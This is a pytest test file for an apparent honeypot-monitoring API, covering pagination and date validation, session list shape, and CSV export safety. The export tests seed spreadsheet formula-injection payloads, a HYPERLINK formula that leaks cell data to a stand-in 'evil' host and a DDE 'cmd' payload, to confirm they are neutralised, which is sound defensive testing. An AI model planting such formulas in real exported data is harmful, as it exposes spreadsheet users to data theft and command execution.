"""Pagination / query-parameter validation and CSV export safety."""

import csv
import io
import json
from datetime import datetime, timedelta, timezone

import pytest

from api import events as events_api
from models import Event, Session, db
from utils.helpers import generate_id
from utils.pagination import BadRequest, parse_pagination, parse_utc_datetime


def _seed_event(app, **overrides):
    with app.app_context():
        fields = {
            "id": generate_id(),
            "event_type": "authentication",
            "protocol": "ssh",
            "source_ip": "10.0.0.1",
            "source_port": 1234,
            "destination_port": 2222,
            "timestamp": datetime.now(timezone.utc),
            "severity": "medium",
        }
        fields.update(overrides)
        db.session.add(Event(**fields))
        db.session.commit()
        return fields["id"]


class TestParsePagination:
    def test_defaults(self):
        assert parse_pagination({}) == (1, 50)

    def test_limit_alias(self):
        assert parse_pagination({"limit": "7"}) == (1, 7)

    def test_clamps_large_per_page(self):
        assert parse_pagination({"per_page": "100000"}) == (1, 200)

    @pytest.mark.parametrize("args", [
        {"per_page": "0"}, {"per_page": "-1"}, {"per_page": "abc"},
        {"page": "0"}, {"page": "x"},
    ])
    def test_rejects_invalid(self, args):
        with pytest.raises(BadRequest):
            parse_pagination(args)


class TestParseUtcDatetime:
    def test_offset_converted_to_naive_utc(self):
        assert parse_utc_datetime("2026-01-01T12:00:00+02:00", "d") == datetime(2026, 1, 1, 10, 0)

    def test_z_suffix(self):
        assert parse_utc_datetime("2026-01-01T12:00:00Z", "d") == datetime(2026, 1, 1, 12, 0)

    def test_naive_kept(self):
        assert parse_utc_datetime("2026-01-01T12:00:00", "d") == datetime(2026, 1, 1, 12, 0)

    def test_invalid(self):
        with pytest.raises(BadRequest):
            parse_utc_datetime("yesterday", "d")


@pytest.mark.parametrize("url", [
    "/api/events?per_page=0",
    "/api/events?per_page=-1",
    "/api/events?page=abc",
    "/api/events?start_date=not-a-date",
    "/api/events/export?end_date=nope",
    "/api/sessions?per_page=0",
    "/api/network-scans?per_page=-1",
    "/api/perimeter/scans?page=0",
    "/api/attackers?per_page=x",
    "/api/credentials?limit=0",
    "/api/dashboard/summary?hours=abc",
    "/api/dashboard/timeline?hours=abc",
    "/api/dashboard/history?days=abc",
])
def test_bad_params_return_400(client, url):
    resp = client.get(url)
    assert resp.status_code == 400
    assert resp.get_json()["error"] == "bad_request"


def test_large_per_page_is_clamped(client, app):
    _seed_event(app)
    data = client.get("/api/events?per_page=100000").get_json()
    assert data["per_page"] == 200


def test_date_filter_honours_offset(client, app):
    base = datetime(2026, 3, 1, 12, 0, tzinfo=timezone.utc)
    _seed_event(app, timestamp=base)
    # 13:30+02:00 is 11:30Z, before the event.
    resp = client.get("/api/events", query_string={"start_date": "2026-03-01T13:30:00+02:00"})
    assert resp.get_json()["total"] == 1
    # 14:30+02:00 is 12:30Z, after the event.
    resp = client.get("/api/events", query_string={"start_date": "2026-03-01T14:30:00+02:00"})
    assert resp.get_json()["total"] == 0


class TestCsvExport:
    def test_formula_cells_are_neutralised(self, client, app):
        _seed_event(app, user_agent='=HYPERLINK("http://evil/?"&A1,"x")',
                    details=json.dumps({"username": "=cmd|' /C calc'!A0"}))
        _seed_event(app, user_agent="+SUM(1)", source_ip="10.0.0.2")
        _seed_event(app, user_agent="@foo", source_ip="10.0.0.3")
        _seed_event(app, user_agent="-2+3", source_ip="10.0.0.4")
        body = client.get("/api/events/export").get_data(as_text=True)
        rows = list(csv.reader(io.StringIO(body)))
        agents = {r[10] for r in rows[1:]}
        assert agents == {"'=HYPERLINK(\"http://evil/?\"&A1,\"x\")", "'+SUM(1)", "'@foo", "'-2+3"}
        for row in rows[1:]:
            for cell in row:
                assert not cell.startswith(("=", "+", "-", "@"))

    def test_commas_quotes_and_newlines_round_trip(self, client, app):
        ua = 'Agent "x", with\nnewline'
        _seed_event(app, user_agent=ua)
        body = client.get("/api/events/export").get_data(as_text=True)
        rows = list(csv.reader(io.StringIO(body)))
        assert len(rows) == 2
        assert rows[1][10] == ua
        assert len(rows[1]) == len(rows[0])

    def test_streams_in_batches(self, client, app, monkeypatch):
        monkeypatch.setattr(events_api, "EXPORT_BATCH_SIZE", 3)
        now = datetime.now(timezone.utc)
        ids = {_seed_event(app, timestamp=now - timedelta(seconds=i % 4)) for i in range(10)}
        resp = client.get("/api/events/export")
        assert resp.is_streamed
        rows = list(csv.reader(io.StringIO(resp.get_data(as_text=True))))
        assert {r[0] for r in rows[1:]} == ids
        assert len(rows) == 11

    def test_csv_safe_helper(self):
        assert events_api.csv_safe(None) == ""
        assert events_api.csv_safe(42) == "42"
        assert events_api.csv_safe("\tx") == "'\tx"
        assert events_api.csv_safe("normal") == "normal"


class TestSessionListShape:
    def test_list_omits_recording_blobs_detail_keeps_them(self, client, app):
        with app.app_context():
            s = Session(
                id=generate_id(), source_ip="10.0.0.1", protocol="ssh",
                start_time=datetime.now(timezone.utc), status="completed",
                commands_count=1,
                commands=json.dumps([{"command": "ls", "timestamp": "t"}]),
                keystrokes=json.dumps([{"key": "l", "timestamp": "t"}]),
                file_transfers=json.dumps([]),
            )
            db.session.add(s)
            db.session.commit()
            sid = s.id

        item = client.get("/api/sessions").get_json()["items"][0]
        for blob in ("keystrokes", "commands", "file_transfers", "threat_intel"):
            assert blob not in item
        assert item["commands_count"] == 1
        assert "last_activity" in item

        detail = client.get(f"/api/sessions/{sid}").get_json()
        assert detail["keystrokes"] == [{"key": "l", "timestamp": "t"}]
        assert detail["commands"][0]["command"] == "ls"
